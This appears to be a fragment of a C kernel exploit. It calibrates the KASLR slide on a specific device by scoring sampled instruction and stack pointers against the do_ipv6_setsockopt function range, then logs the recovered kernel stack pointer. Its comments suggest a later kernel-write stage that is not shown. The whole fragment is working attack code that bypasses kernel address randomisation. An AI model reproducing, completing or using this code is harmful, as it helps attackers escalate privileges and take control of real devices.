    /* --- slide calibration (candidate slides come from the samples) ----
     * The virtual KASLR offset on this device is huge (0x167c600000 = 96 GiB),
     * so scanning a range is pointless: a sample that could be inside
     * do_ipv6_setsockopt implies exactly one 2 MiB-aligned slide.  Derive those
     * candidates and score them by how many samples agree on one SP. */
    {
        uint64_t best_slide = 0, best_sp = 0;
        int best_n = 0, best_bad = 0, runner_up = 0;

        for (i = 0; i < ns; i++) {
            uint64_t cand = (samp[i].ip - Y7S_DO_IPV6_SETSOCK_STATIC) & ~0x1FFFFFULL;
            uint64_t lo = Y7S_DO_IPV6_SETSOCK_STATIC + cand;
            uint64_t hi = lo + Y7S_DO_IPV6_SETSOCK_SPAN;
            uint64_t one = 0;
            int cnt = 0, bad = 0, k;

            if (cand > 0x4000000000ULL) continue;   /* not a plausible slide */
            for (k = 0; k < ns; k++) {
                if (samp[k].ip < lo || samp[k].ip >= hi) continue;
                if (!cnt) one = samp[k].sp;
                else if (samp[k].sp != one) bad++;
                cnt++;
            }
            if (bad) continue;
            if (cnt > best_n) {
                if (best_slide && cand != best_slide && best_n > runner_up)
                    runner_up = best_n;
                best_n = cnt;
                best_slide = cand;
                best_sp = one;
            } else if (cnt > runner_up) {
                runner_up = cnt;
            }
        }
        lg("[setsp] best candidate: slide=%#llx hits=%d runner_up=%d sp=%#llx "
           "in-page=%#llx\n",
           (unsigned long long)best_slide, best_n, runner_up,
           (unsigned long long)best_sp,
           (unsigned long long)(best_sp & 0x3FFFULL));
        if (!best_slide || best_n < KSP_MIN_HITS) {
            lg("[setsp] no usable slide candidate (need %d agreeing hits) -> "
               "STOP, nothing written\n", KSP_MIN_HITS);
            return -1;
        }
        if ((uint64_t)runner_up * 3 > (uint64_t)best_n) {
            lg("[setsp] ambiguous winners (%d vs %d) -> STOP\n",
               best_n, runner_up);
            return -1;
        }
        g_slide = best_slide;
        *out_copy_sp = best_sp;
        lg("[setsp] slide=%#llx copy_sp=%#llx hits=%d\n",
           (unsigned long long)g_slide, (unsigned long long)best_sp, best_n);
        (void)best_bad;
    }

